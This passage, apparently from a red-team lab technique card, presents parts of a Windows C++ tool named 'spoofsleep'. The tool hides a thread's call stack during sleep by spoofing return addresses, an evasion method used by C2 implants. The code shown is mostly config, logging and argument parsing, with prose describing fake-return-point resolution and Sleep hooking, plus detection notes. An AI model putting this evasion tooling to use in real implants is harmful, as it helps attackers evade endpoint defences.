    auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(
                  std::chrono::system_clock::now().time_since_epoch()).count();
    std::time_t sec = static_cast<std::time_t>(ms / 1000);
    std::tm utc{};
    gmtime_s(&utc, &sec);  // 转换失败概率极低；仍按零初始化 tm 兜底
    char buf[40];
    std::snprintf(buf, sizeof(buf), "%04d-%02d-%02dT%02d:%02d:%02d.%03lldZ",
                  utc.tm_year + 1900, utc.tm_mon + 1, utc.tm_mday,
                  utc.tm_hour, utc.tm_min, utc.tm_sec,
                  static_cast<long long>(ms % 1000));
    return buf;
}
// emitLog：按 D02 第 4 节向 stderr 输出一行 JSON Lines；输入级别、事件名、rc、msg 与可选 err/bytes/duration_ms。
// 失败分支：lvl < g_logLevel 直接丢弃；msg/err 截断到 256 字节；写失败不影响退出码。
static void emitLog(int lvl, const char* levelName, const char* event, int rc,
                    const std::string& msg, const char* err = nullptr,
                    long long bytes = -1, long long durationMs = -1) {
    // 阈值过滤：低于当前级别的日志不输出
    if (lvl < g_logLevel) return;
    std::string msgPart = msg.substr(0, 256);  // 防止单行日志过长
    // 按固定字段顺序拼行：component 固定 stackspoof，session_id/task_id 恒为空串
    std::string line = "{\"ts\":\"" + utcNow() + "\",\"level\":\"" + levelName +
        "\",\"component\":\"stackspoof\",\"event\":\"" + jsonEscape(event) +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + jsonEscape(msgPart) + "\"";
    // 可选字段仅在非空/非负时追加，不写 null 占位
    if (err && *err) line += ",\"err\":\"" + jsonEscape(std::string(err).substr(0, 256)) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    if (durationMs >= 0) line += ",\"duration_ms\":" + std::to_string(durationMs);
    // 写 stderr 并刷新；重定向失败不影响调用方流程
    std::fprintf(stderr, "%s\n", (line + "}").c_str());
    std::fflush(stderr);
}
// winErr：把 Win32 错误码格式化为十进制文本，不调用 FormatMessage，避免本地化差异。
static std::string winErr(DWORD e) {
    char buf[64];
    std::snprintf(buf, sizeof(buf), "Win32 error %lu", static_cast<unsigned long>(e));
    return buf;
}
```

条件：见卡头前提；本段另需 `stderr` 可写；重定向日志时由调用方放到仅当前用户可读写的隔离文件，用完删除。
检测/噪声：无独立行为，随主流程各阶段触发；日志为本程序自产记录而非系统遥测，不含绝对地址、栈内容、配置原文或密钥。

### 3. spoofsleep.cpp 第 3/13 段：UTF-8 校验与 JSON 字符串解析

本段提供 `validUtf8` 与 `skipWs`、`parseJsonString`、`appendUtf8Cp`：前者按 RFC 3629 拒绝截断序列、非法续字节、过长编码、超 U+10FFFF 与代理区码点；`parseJsonString` 解析扁平 JSON 的字符串键值，支持常见转义与 BMP `\uXXXX`（拒绝代理区与非法转义）。失败由配置加载段统一归 `E_JSON`（退出 3）。

```cpp
// spoofsleep.cpp 第 3/13 段：UTF-8 校验与 JSON 字符串解析
// validUtf8：按 RFC 3629 逐码点校验输入字节串；返回 true 表示全部合法，false 表示截断、非法续字节、
// 过长编码、超过 U+10FFFF 或 UTF-16 代理区码点。输入为配置文本，调用方将失败归 E_JSON。
static bool validUtf8(const std::string& s) {
    size_t i = 0;
    // 逐码点扫描，i 为当前码点首字节偏移
    while (i < s.size()) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        // ASCII 单字节直接跳过
        if (c < 0x80) { ++i; continue; }
        // 按首字节高位模式确定 2/3/4 字节序列长度，其余模式非法
        size_t n = (c & 0xE0) == 0xC0 ? 2 : (c & 0xF0) == 0xE0 ? 3 :
                   (c & 0xF8) == 0xF0 ? 4 : 0;
        if (!n || i + n > s.size()) return false;  // 长度非法或剩余字节不足
        // 取首字节有效低位作为码点初值
        unsigned int cp = c & (0x7F >> n);
        // 逐个校验续字节并拼出码点
        for (size_t k = 1; k < n; ++k) {
            unsigned char d = static_cast<unsigned char>(s[i + k]);
            if ((d & 0xC0) != 0x80) return false;  // 续字节必须为 10xxxxxx
            cp = (cp << 6) | (d & 0x3F);           // 合并低 6 位载荷
        }
        // 拒绝过长编码、大于 U+10FFFF 与代理区 D800..DFFF
        if ((n == 2 && cp < 0x80) || (n == 3 && cp < 0x800) ||
            (n == 4 && cp < 0x10000) || cp > 0x10FFFF ||
            (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        i += n;  // 前进一个完整码点
    }
    return true;  // 全部字节合法
}
// skipWs：跳过 JSON 允许的空白字符（空格、制表、回车、换行）；原地推进位置 p，无返回值。
static void skipWs(const std::string& s, size_t& p) {
    while (p < s.size() && (s[p] == ' ' || s[p] == '\t' || s[p] == '\r' || s[p] == '\n')) ++p;
}
// appendUtf8Cp：把 0x0000..0xFFFF 的非代理码点编码为 1–3 字节 UTF-8 追加到 out；输入非法由调用方提前拒绝。
static void appendUtf8Cp(std::string& out, unsigned int cp) {
    if (cp <= 0x7F) out += static_cast<char>(cp);
    else if (cp <= 0x7FF) {
        out += static_cast<char>(0xC0 | (cp >> 6));
        out += static_cast<char>(0x80 | (cp & 0x3F));
    } else {
        out += static_cast<char>(0xE0 | (cp >> 12));
        out += static_cast<char>(0x80 | ((cp >> 6) & 0x3F));
        out += static_cast<char>(0x80 | (cp & 0x3F));
    }
}
// parseJsonString：从游标 p 解析以双引号起始的 JSON 字符串并解码到 out；
// 返回 true 表示闭合；未闭合、原始控制字符、非法转义、代理码点或非法 \u 返回 false。
static bool parseJsonString(const std::string& s, size_t& p, std::string& out) {
    if (p >= s.size() || s[p] != '"') return false;  // 起始必须是双引号
    ++p;
    out.clear();
    while (p < s.size()) {
        unsigned char c = static_cast<unsigned char>(s[p++]);
        if (c == '"') return true;                    // 未转义引号结束字符串
        if (c < 0x20) return false;                   // RFC 8259 禁止未转义控制字符
        if (c != '\\') { out += static_cast<char>(c); continue; }  // 普通字节与 UTF-8 原样追加
        if (p >= s.size()) return false;              // 反斜杠处于末尾，缺少转义字符
        char e = s[p++];                              // 读取转义类型
        switch (e) {
        case '"': out += '"'; break;
        case '\\': out += '\\'; break;
        case '/': out += '/'; break;
        case 'b': out += '\b'; break;
        case 'f': out += '\f'; break;
        case 'n': out += '\n'; break;
        case 'r': out += '\r'; break;
        case 't': out += '\t'; break;
        case 'u': {
            // 需 4 位十六进制码元；本卡配置键值仅需 BMP，拒绝代理区码点
            if (p + 4 > s.size()) return false;
            unsigned int cp = 0;
            for (int k = 0; k < 4; ++k) {
                char h = s[p++];
                int d = (h >= '0' && h <= '9') ? h - '0' :
                        (h >= 'a' && h <= 'f') ? h - 'a' + 10 :
                        (h >= 'A' && h <= 'F') ? h - 'A' + 10 : -1;
                if (d < 0) return false;
                cp = (cp << 4) | static_cast<unsigned int>(d);
            }
            if (cp >= 0xD800 && cp <= 0xDFFF) return false;  // 不支持代理对，直接拒绝
            appendUtf8Cp(out, cp);
            break;
        }
        default: return false;  // 未知转义序列非法
        }
    }
    return false;  // 文本耗尽仍未见闭合引号
}
```

条件：见卡头前提；本段为纯内存字节/字符串处理，无额外系统前提；输入文本已由配置加载段限制在 1 MiB 内。
检测/噪声：无独立行为，随主流程（配置加载）触发；不产生文件、进程、线程或网络事件。

### 4. spoofsleep.cpp 第 4/13 段：扁平 JSON 解析、字段表与配置文件读取

本段定义 `FlatJson` 保存扁平对象的字符串、整数与布尔字段，`parseFlatJson` 对配置做严格语法校验：≤1 MiB、无 UTF-8 BOM、顶层对象、拒绝嵌套对象/数组、重复键、非法数字与尾随内容；`readFileText` 只读打开配置文件并按结果区分不存在、权限拒绝、超限与其他 I/O 错误，供配置加载段映射到 D02 短码与退出码。

```cpp
// spoofsleep.cpp 第 4/13 段：扁平 JSON 解析、字段表与配置文件读取
// FlatJson：按值类型分组保存顶层键值；hasKey 跨三组检查重复键，重复键由 parseFlatJson 拒绝。
struct FlatJson {
    std::vector<std::pair<std::string, std::string>> strs;  // 字符串字段：log_level、fake_ret_addr
    std::vector<std::pair<std::string, int64_t>> nums;      // 整数字段：sleep_ms、spoof_depth
    std::vector<std::pair<std::string, bool>> bools;        // 布尔字段：本卡未知，用于计数告警
    // hasKey：查询键是否已出现在任一值类型分组中，供解析阶段拒绝重复键。
    bool hasKey(const std::string& k) const {
        for (const auto& x : strs) if (x.first == k) return true;
        for (const auto& x : nums) if (x.first == k) return true;
        for (const auto& x : bools) if (x.first == k) return true;
        return false;
    }
};
// parseI64Decimal：把十进制字符串（可选负号）完整转 int64_t，检查溢出；返回 false 表示非法或超范围。
static bool parseI64Decimal(const std::string& t, int64_t& out) {
    if (t.empty()) return false;
    size_t i = 0;
    bool neg = false;
    if (t[0] == '-') { neg = true; i = 1; }
    if (i >= t.size()) return false;  // 只有负号，没有数字
    uint64_t v = 0;
    const uint64_t limit = neg ? 9223372036854775808ULL : 9223372036854775807ULL;
    for (; i < t.size(); ++i) {
        if (t[i] < '0' || t[i] > '9') return false;  // 只接受十进制数字
        uint64_t d = static_cast<uint64_t>(t[i] - '0');
        if (v > (limit - d) / 10) return false;      // 乘法前检查溢出
        v = v * 10 + d;
    }
    out = neg ? static_cast<int64_t>(0 - v) : static_cast<int64_t>(v);
    return true;
}
// parseFlatJson：解析并校验扁平 JSON 顶层对象，输出三类字段表 out。
// 返回 true 表示大小/编码/语法/唯一键约束通过；false 表示空、超 1 MiB、BOM、顶层非对象、
// 嵌套对象或数组、重复键、非法数字、非法转义或尾随内容，由调用方归 E_JSON（退出 3）。
static bool parseFlatJson(const std::string& s, FlatJson& out) {
    if (s.empty() || s.size() > kMaxCfgBytes) return false;  // 空文件或超过 1 MiB
    // 拒绝 UTF-8 BOM（EF BB BF），避免旧编辑器写入后解析键名失败
    if (s.size() >= 3 && static_cast<unsigned char>(s[0]) == 0xEF &&
        static_cast<unsigned char>(s[1]) == 0xBB &&
        static_cast<unsigned char>(s[2]) == 0xBF) return false;
    size_t p = 0;
    skipWs(s, p);
    if (p >= s.size() || s[p] != '{') return false;  // 顶层必须是 JSON 对象
    ++p;
    skipWs(s, p);
    // 空对象合法且其后不得有尾随内容
    if (p < s.size() && s[p] == '}') { ++p; skipWs(s, p); return p == s.size(); }
    while (p < s.size()) {
        skipWs(s, p);
        std::string key;
        if (!parseJsonString(s, p, key)) return false;  // 键必须是合法 JSON 字符串
        skipWs(s, p);
        if (p >= s.size() || s[p] != ':') return false; // 键后必须紧跟冒号
        ++p;
        skipWs(s, p);
        if (p >= s.size()) return false;                // 冒号后缺少值
        if (out.hasKey(key)) return false;              // 重复键拒绝
        char c = s[p];
        if (c == '{' || c == '[') return false;         // 本卡只接受扁平对象，拒绝嵌套
        if (c == '"') {                                 // 字符串值
            std::string val;
            if (!parseJsonString(s, p, val)) return false;
            out.strs.push_back({key, val});
        } else if (s.compare(p, 4, "true") == 0) {      // true 字面量
            p += 4;
            out.bools.push_back({key, true});
        } else if (s.compare(p, 5, "false") == 0) {     // false 字面量
            p += 5;
            out.bools.push_back({key, false});
        } else if (c == '-' || (c >= '0' && c <= '9')) { // 十进制整数（不允许小数/指数）
            size_t start = p;
            if (s[p] == '-') ++p;                       // 可选负号（最终范围校验会拒绝负值）
            if (p >= s.size() || s[p] < '0' || s[p] > '9') return false;
            if (s[p] == '0') {                          // 前导零仅允许单独的 0
                ++p;
                if (p < s.size() && s[p] >= '0' && s[p] <= '9') return false;
            } else {
                while (p < s.size() && s[p] >= '0' && s[p] <= '9') ++p;
            }
            int64_t val = 0;
            if (!parseI64Decimal(s.substr(start, p - start), val)) return false;
            out.nums.push_back({key, val});
        } else {
            return false;                               // null、多行值或其他字面量一律拒绝
        }
        skipWs(s, p);
        if (p >= s.size()) return false;                // 值后过早结束，缺少逗号或右花括号
        if (s[p] == ',') {                              // 逗号继续下一对
            ++p;
            continue;
        }
        if (s[p] == '}') {                              // 右花括号结束顶层对象
            ++p;
            break;
        }
        return false;                                   // 非逗号也非右花括号即语法错误
    }
    skipWs(s, p);
    return p == s.size();                               // 拒绝尾随内容
}
// FileReadStatus：配置文件读取结果分类，供 loadConfig 精确映射到 E_ARG/E_PERM/E_JSON/E_INTERNAL。
enum class FileReadStatus { Ok, NotFound, Denied, TooLarge, Error };
// readFileText：以只读共享方式把配置文件整文件读入 out，限制 0..1 MiB；
// 返回 Ok 表示读出完整；NotFound/Denied/TooLarge/Error 由调用方分别处理。
static FileReadStatus readFileText(const std::string& path, std::string& out) {
    HANDLE h = CreateFileA(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);  // 只读打开
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) return FileReadStatus::NotFound;
        if (e == ERROR_ACCESS_DENIED) return FileReadStatus::Denied;
        return FileReadStatus::Error;
    }
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart < 0 || sz.QuadPart > kMaxCfgBytes) {
        CloseHandle(h);  // 大小查询失败或超限：先关闭句柄
        return FileReadStatus::TooLarge;
    }
    out.resize(static_cast<size_t>(sz.QuadPart));
    DWORD got = 0;
    // 空文件不调用 ReadFile（零长度读行为依赖实现），由 parseFlatJson 按空文件拒绝
    BOOL ok = out.empty() ? TRUE : ReadFile(h, &out[0], static_cast<DWORD>(out.size()), &got, nullptr);
    CloseHandle(h);  // 无论成功失败都关闭句柄
    // 拒绝短读，避免解析不完整 JSON
    if (!ok || got != static_cast<DWORD>(out.size())) return FileReadStatus::Error;
    return FileReadStatus::Ok;
}

```

条件：见卡头前提；本段另需配置路径长度 ≤260 字符、文件为常规文件且可读；空文件与超 1 MiB 文件都由本段或加载段拒绝。
检测/噪声：读取本地配置文件属本机文件访问（若主机审计/EDR 覆盖文件读取，可产生相应读取记录）；解析为纯内存操作，不产生进程、线程或网络事件。

### 5. spoofsleep.cpp 第 5/13 段：命令行选项、默认值与数值解析

本段定义 `Options` 保存四层合并前的配置与来源标记，`initDefaults` 写入编译期默认宏，`parseU64Decimal`/`parseHexU64` 做防溢出十进制与 `0x` 十六进制解析，`usage` 打印用法，`parseArgs` 逐项解析 `--help`、`--selftest`、`--config`、`--log-level`、`--sleep-ms`、`--spoof-depth` 与 `--fake-ret-addr`。缺值、未知参数与数值越界统一抛 `CardError(1,"E_ARG")`；`--help` 只置标记，由 `main` 打印后退出 0，不读取配置。

```cpp
// spoofsleep.cpp 第 5/13 段：命令行选项、默认值与数值解析
// 编译期默认宏对应 D02 的 <CONFIG_FILE>/<LOG_LEVEL> 与本卡 <SLEEP_MS>/<SPOOF_DEPTH>/<FAKE_RET_ADDR>；
// 仅为无外部配置时的隔离靶场默认值，不写真实地址与凭据。
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_SLEEP_MS_DEFAULT
#define CSKF_SLEEP_MS_DEFAULT 1000
#endif
#ifndef CSKF_SPOOF_DEPTH_DEFAULT
#define CSKF_SPOOF_DEPTH_DEFAULT 1
#endif
#ifndef CSKF_FAKE_RET_ADDR_DEFAULT
#define CSKF_FAKE_RET_ADDR_DEFAULT "auto"
#endif

// Options：四层配置合并的工作结构；命令行显式设置时置对应 cli* 标记，后续层不得覆盖。
struct Options {
    std::string configPath;         // <CONFIG_FILE> 路径
    bool configExplicit = false;    // 命令行或 CSKF_CONFIG 显式指定，缺失时按 E_ARG
    std::string logLevel;           // <LOG_LEVEL> 枚举文本
    bool cliLogLevel = false;       // 命令行已设置日志级别
    DWORD sleepMs = 1000;           // <SLEEP_MS>
    bool cliSleepMs = false;        // 命令行已设置睡眠毫秒
    DWORD spoofDepth = 1;           // <SPOOF_DEPTH>
    bool cliSpoofDepth = false;     // 命令行已设置伪装深度
    std::string fakeSpec;           // <FAKE_RET_ADDR> 文本（auto/zero/0xHEX）
    bool cliFake = false;           // 命令行已设置伪返回地址
    bool selftest = false;          // --selftest 只读模式
    bool help = false;              // --help 打印用法
};

// initDefaults：把编译期默认宏写入 Options；随后 parseArgs 覆盖命令行显式项。
static void initDefaults(Options& o) {
    o.configPath = CSKF_CONFIG_DEFAULT;
    o.logLevel = CSKF_LOG_LEVEL_DEFAULT;
    o.sleepMs = static_cast<DWORD>(CSKF_SLEEP_MS_DEFAULT);
    o.spoofDepth = static_cast<DWORD>(CSKF_SPOOF_DEPTH_DEFAULT);
    o.fakeSpec = CSKF_FAKE_RET_ADDR_DEFAULT;
}

// parseU64Decimal：逐字符解析无符号十进制整数并检查溢出；空串、非数字或超出 UINT64_MAX 返回 false。
static bool parseU64Decimal(const char* s, uint64_t& out) {
    if (!s || !*s) return false;
    uint64_t v = 0;
    for (const char* p = s; *p; ++p) {
        if (*p < '0' || *p > '9') return false;  // 拒绝符号、空白与十六进制前缀
        uint64_t d = static_cast<uint64_t>(*p - '0');
        if (v > (UINT64_MAX - d) / 10) return false;  // 乘法前检查溢出，防止回绕绕过范围校验
        v = v * 10 + d;
    }
    out = v;
    return true;
}
// parseHexU64：解析 0x/0X 开头的十六进制整数（至少 1 位，最多 16 位）；非法字符或溢出返回 false。
static bool parseHexU64(const char* s, uint64_t& out) {
    if (!s || !*s) return false;
    if (!(s[0] == '0' && (s[1] == 'x' || s[1] == 'X'))) return false;
    const char* p = s + 2;
    if (!*p) return false;  // 只有 0x 没有数字
    uint64_t v = 0;
    int digits = 0;
    for (; *p; ++p, ++digits) {
        if (digits >= 16) return false;  // 超过 64 位十六进制表示范围
        int d = (*p >= '0' && *p <= '9') ? *p - '0' :
                (*p >= 'a' && *p <= 'f') ? *p - 'a' + 10 :
                (*p >= 'A' && *p <= 'F') ? *p - 'A' + 10 : -1;
        if (d < 0) return false;
        // 16 位以内仍做溢出检查，防止极端写法的回绕
        uint64_t ud = static_cast<uint64_t>(d);
        if (v > (UINT64_MAX - ud) / 16) return false;
        v = v * 16 + ud;
    }
    out = v;
    return true;
}
// usage：向 stdout 打印用法、默认值与帧指针构建提示；无输入与返回值。
static void usage() {
    std::printf("spoofsleep (R-C2X-215 ThreadStackSpoofer sleep stack hiding, own lab process only)\n"
                "  --config <file>              JSON config (CLI > CSKF_* > JSON > macro defaults)\n"
                "  --log-level <L>              DEBUG|INFO|WARN|ERROR (default INFO)\n"
                "  --sleep-ms <ms>              1..300000 (default 1000)\n"
                "  --spoof-depth <n>            1..4 frame return slots above current frame (default 1)\n"
                "  --fake-ret-addr <spec>       auto|zero|0xHEX (default auto)\n"
                "  --selftest                   read-only checks; no hook, no thread, no stack write\n"
                "  --help                       print this message\n"
                "Build with /Od /Oy- to keep RBP frame pointers; CET UserShadowStack must be off.\n");
}
// parseArgs：顺序扫描 argv 并把显式项写入 Options；未知参数、缺值、非法数值或越界抛 E_ARG（退出 1）。
static void parseArgs(int argc, char** argv, Options& o) {
    for (int i = 1; i < argc; ++i) {
        std::string a(argv[i]);
        // need lambda：取当前选项的下一参数；缺值时抛 E_ARG，不读取越界 argv。
        auto need = [&](const char* name) -> const char* {
            if (i + 1 >= argc) throw CardError(1, "E_ARG", std::string(name) + " requires a value");
            return argv[++i];
        };
        if (a == "--help") {
            o.help = true;  // 只置标记；main 打印用法后退出，不校验其他配置
            return;
        }
        if (a == "--selftest") {
            o.selftest = true;
            continue;
        }
        if (a == "--config") {
            const char* v = need("--config");
            if (!*v) throw CardError(1, "E_ARG", "--config requires a non-empty path");
            o.configPath = v;
            o.configExplicit = true;  // 显式路径不存在时按 E_ARG 拒绝
        } else if (a == "--log-level") {
            const char* v = need("--log-level");
            if (!*v) throw CardError(1, "E_ARG", "--log-level requires a non-empty value");
            o.logLevel = v;
            o.cliLogLevel = true;
        } else if (a == "--sleep-ms") {
            uint64_t v = 0;
            if (!parseU64Decimal(need("--sleep-ms"), v) || v < 1 || v > kMaxSleepMs)
                throw CardError(1, "E_ARG", "--sleep-ms out of range 1..300000");
            o.sleepMs = static_cast<DWORD>(v);
            o.cliSleepMs = true;
        } else if (a == "--spoof-depth") {
            uint64_t v = 0;
            if (!parseU64Decimal(need("--spoof-depth"), v) || v < 1 || v > kMaxSpoofDepth)
                throw CardError(1, "E_ARG", "--spoof-depth out of range 1..4");
            o.spoofDepth = static_cast<DWORD>(v);
            o.cliSpoofDepth = true;
        } else if (a == "--fake-ret-addr") {
            const char* v = need("--fake-ret-addr");
            if (!*v) throw CardError(1, "E_ARG", "--fake-ret-addr requires a value");
            o.fakeSpec = v;
            o.cliFake = true;
        } else {
            throw CardError(1, "E_ARG", "unknown argument: " + a);  // 未知选项不静默忽略
        }
    }
}
```

条件：见卡头前提；本段只读 argv 与内存，不访问配置/系统模块、不写栈；`--help` 在 `main` 中打印后退出 0。
检测/噪声：参数解析不产生系统遥测；非法参数写 `fatal` 日志（`E_ARG`）后退出 1，不安装 hook、不创建线程。

### 6. spoofsleep.cpp 第 6/13 段：四层配置合并与最终校验

本段实现 `loadConfig`：在命令行选项之后依次合并配置文件层（默认路径缺失跳过、显式缺失退出 1、读取被拒退出 4、非法 JSON 退出 3）、`CSKF_*` 环境变量层（非空才覆盖；数字解析失败归 `E_VERIFY`）与最终校验（枚举、数值范围、`fake_ret_addr` 格式归 `E_ARG`）。JSON 字段类型不符归 `E_VERIFY`；未知字段只记一次计数 WARN，不打印字段名与值。成功后写入 `g_logLevel`、`g_sleepMs`、`g_spoofDepth` 并发 `config.loaded`。

```cpp
// spoofsleep.cpp 第 6/13 段：四层配置合并与最终校验
// isKnownField：判断键名是否为本卡已知字段，用于统计未知字段与识别类型不符。
static bool isKnownField(const std::string& k) {
    return k == "log_level" || k == "sleep_ms" || k == "spoof_depth" || k == "fake_ret_addr";
}
// loadConfig：完成配置路径解析、JSON 文件层、环境变量层与最终校验；输入 Options（含 CLI 显式标记），
// 输出写入 Options 最终字段与全局配置；失败抛 CardError（E_ARG/E_PERM/E_JSON/E_VERIFY/E_INTERNAL）。
static void loadConfig(Options& o) {
    // 1) 配置路径：命令行 --config 优先；否则 CSKF_CONFIG；否则编译期默认路径。
    if (!o.configExplicit) {
        const char* envCfg = std::getenv("CSKF_CONFIG");
        if (envCfg && *envCfg) { o.configPath = envCfg; o.configExplicit = true; }
    }
    if (o.configPath.empty() || o.configPath.size() > 260)
        throw CardError(1, "E_ARG", "config path empty or longer than 260 chars");
    // 2) 读取配置文件：默认路径不存在时跳过文件层；显式路径不存在或不可读按 E_ARG。
    std::string raw;
    FileReadStatus frs = readFileText(o.configPath, raw);
    if (frs == FileReadStatus::NotFound) {
        if (o.configExplicit) throw CardError(1, "E_ARG", "explicit config file not found");
        emitLog(2, "WARN", "config.load", 0, "default config missing; skipped JSON layer",
                winErr(ERROR_FILE_NOT_FOUND).c_str());
    } else if (frs == FileReadStatus::Denied) {
        throw CardError(4, "E_PERM", "config read denied");
    } else if (frs == FileReadStatus::TooLarge) {
        throw CardError(3, "E_JSON", "config exceeds 1 MiB");
    } else if (frs == FileReadStatus::Error) {
        throw CardError(2, "E_INTERNAL", "config read failed");
    } else {
        // 3) JSON 文件层：先验证编码与严格扁平语法，再按字段类型提取。
        if (!validUtf8(raw)) throw CardError(3, "E_JSON", "config is not valid UTF-8");
        FlatJson fj;
        if (!parseFlatJson(raw, fj)) throw CardError(3, "E_JSON", "invalid, non-flat or trailing JSON");
        int unknown = 0;
        // 字符串字段：log_level 与 fake_ret_addr；sleep_ms/spoof_depth 出现在字符串组说明类型不符。
        for (const auto& kv : fj.strs) {
            if (kv.first == "log_level") {
                if (!o.cliLogLevel) o.logLevel = kv.second;
            } else if (kv.first == "fake_ret_addr") {
                if (!o.cliFake) o.fakeSpec = kv.second;
            } else if (kv.first == "sleep_ms" || kv.first == "spoof_depth") {
                throw CardError(3, "E_VERIFY", "JSON field " + kv.first + " must be a number");
            } else {
                ++unknown;
            }
        }
        // 整数字段：sleep_ms 与 spoof_depth；log_level/fake_ret_addr 出现在数字组说明类型不符。
        for (const auto& kv : fj.nums) {
            if (kv.first == "sleep_ms") {
                if (kv.second < 0 || kv.second > 4294967295LL)
                    throw CardError(3, "E_VERIFY", "JSON sleep_ms outside uint32 range");
                if (!o.cliSleepMs) o.sleepMs = static_cast<DWORD>(kv.second);
            } else if (kv.first == "spoof_depth") {
                if (kv.second < 0 || kv.second > 4294967295LL)
                    throw CardError(3, "E_VERIFY", "JSON spoof_depth outside uint32 range");
                if (!o.cliSpoofDepth) o.spoofDepth = static_cast<DWORD>(kv.second);
            } else if (kv.first == "log_level" || kv.first == "fake_ret_addr") {
                throw CardError(3, "E_VERIFY", "JSON field " + kv.first + " must be a string");
            } else {
                ++unknown;
            }
        }
        // 布尔字段：四个已知字段都不接受布尔值，其余未知字段计数。
        for (const auto& kv : fj.bools) {
            if (isKnownField(kv.first))
                throw CardError(3, "E_VERIFY", "JSON field " + kv.first + " has wrong type");
            ++unknown;
        }
        if (unknown > 0) emitLog(2, "WARN", "config.unknown", 0,
                                 "unknown JSON fields ignored: count=" + std::to_string(unknown));
    }
    // 4) 环境变量层：仅命令行未显式设置时读取；空值视为未设置。
    if (!o.cliLogLevel) if (const char* v = std::getenv("CSKF_LOG_LEVEL"); v && *v) o.logLevel = v;
    if (!o.cliFake) if (const char* v = std::getenv("CSKF_FAKE_RET_ADDR"); v && *v) o.fakeSpec = v;
    if (!o.cliSleepMs) if (const char* v = std::getenv("CSKF_SLEEP_MS"); v && *v) {
        uint64_t n = 0;
        if (!parseU64Decimal(v, n)) throw CardError(3, "E_VERIFY", "CSKF_SLEEP_MS is not decimal");
        if (n > 0xFFFFFFFFULL) throw CardError(1, "E_ARG", "CSKF_SLEEP_MS out of range");
        o.sleepMs = static_cast<DWORD>(n);
    }
    if (!o.cliSpoofDepth) if (const char* v = std::getenv("CSKF_SPOOF_DEPTH"); v && *v) {
        uint64_t n = 0;
        if (!parseU64Decimal(v, n)) throw CardError(3, "E_VERIFY", "CSKF_SPOOF_DEPTH is not decimal");
        if (n > 0xFFFFFFFFULL) throw CardError(1, "E_ARG", "CSKF_SPOOF_DEPTH out of range");
        o.spoofDepth = static_cast<DWORD>(n);
    }
    // 5) 最终校验：枚举、数值范围与 fake_ret_addr 格式；失败统一 E_ARG（退出 1）。
    if (levelOf(o.logLevel.c_str()) < 0)
        throw CardError(1, "E_ARG", "log_level must be DEBUG/INFO/WARN/ERROR");
    if (o.sleepMs < 1 || o.sleepMs > kMaxSleepMs)
        throw CardError(1, "E_ARG", "sleep_ms out of range 1..300000");
    if (o.spoofDepth < 1 || o.spoofDepth > kMaxSpoofDepth)
        throw CardError(1, "E_ARG", "spoof_depth out of range 1..4");
    bool fakeOk = false;
    if (o.fakeSpec == "auto" || o.fakeSpec == "zero") {
        fakeOk = true;
    } else {
        uint64_t v = 0;
        fakeOk = parseHexU64(o.fakeSpec.c_str(), v);  // 显式地址格式在最终校验；合法性在解析段检查
    }
    if (!fakeOk) throw CardError(1, "E_ARG", "fake_ret_addr must be auto, zero or 0xHEX");
    // 6) 应用最终配置并输出不含地址的摘要；模式只输出 auto/zero/explicit。
    g_logLevel = levelOf(o.logLevel.c_str());
    g_sleepMs = o.sleepMs;
    g_spoofDepth = o.spoofDepth;
    const char* fakeModeText = (o.fakeSpec == "zero") ? "zero" : (o.fakeSpec == "auto") ? "auto" : "explicit";
    emitLog(1, "INFO", "config.loaded", 0,
            "config loaded: log_level=" + o.logLevel + " sleep_ms=" + std::to_string(o.sleepMs) +
            " spoof_depth=" + std::to_string(o.spoofDepth) + " fake=" + fakeModeText);
}
```

条件：见卡头前提；配置示例只在临时目录使用；合并过程只读环境变量与配置文件，不修改全局环境、不写配置文件；未知字段与默认缺失只产生 WARN。
检测/噪声：配置加载产生本地文件读取与 `stderr` JSON Lines（`config.load` WARN、`config.unknown` WARN、`config.loaded` INFO），不产生网络、进程、线程或内存保护事件。

### 7. spoofsleep.cpp 第 7/13 段：系统模块校验、伪返回点解析与 ntdll 导出解析

本段校验模块是否位于 System32、生成不含绝对地址的「模块短名 + RVA」描述，并实现 `resolveFakeTarget`：`zero` 直接返回 0；`auto` 在 `kernel32!BaseThreadInitThunk`（回退 `kernelbase!BaseThreadInitThunk`、`ntdll!RtlUserThreadStart`）中用 `.pdata` 查函数区间、扫描函数体内 `E8 rel32` 直接 call 取下一指令作合法返回点（找不到回退 `BeginAddress + SizeOfProlog`）；`0xHEX` 校验可执行映像、`.pdata` 函数体与 System32 模块范围。`resolveNtdllFunctions` 解析 `NtDelayExecution`/`RtlRestoreContext`，`resolveSleepTarget` 解析并校验 `Sleep` 属主模块。

```cpp
// spoofsleep.cpp 第 7/13 段：系统模块校验、伪返回点解析与 ntdll 导出解析
// isSystem32Module：核对已加载模块的完整路径位于系统目录下，防止同名 DLL 搜索顺序劫持。
static bool isSystem32Module(HMODULE mod) {
    wchar_t path[MAX_PATH] = {}, sys[MAX_PATH] = {};
    if (!mod || !GetModuleFileNameW(mod, path, MAX_PATH) || !GetSystemDirectoryW(sys, MAX_PATH))
        return false;
    std::wstring p(path), s(sys);
    // 统一转小写做前缀比较，忽略盘符与目录大小写差异
    for (auto& c : p) c = static_cast<wchar_t>(towlower(c));
    for (auto& c : s) c = static_cast<wchar_t>(towlower(c));
    if (s.empty() || s.back() != L'\\') s += L'\\';
    return p.size() > s.size() && p.compare(0, s.size(), s) == 0;
}
// describeAddress：把地址描述为「小写模块短名 + 模块内 RVA」，不向日志暴露绝对地址；
// 返回 false 表示查询属主模块或文件名失败。
static bool describeAddress(uintptr_t addr, std::string& moduleName, uint64_t& rva) {
    HMODULE mod = nullptr;
    if (!GetModuleHandleExA(GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS |
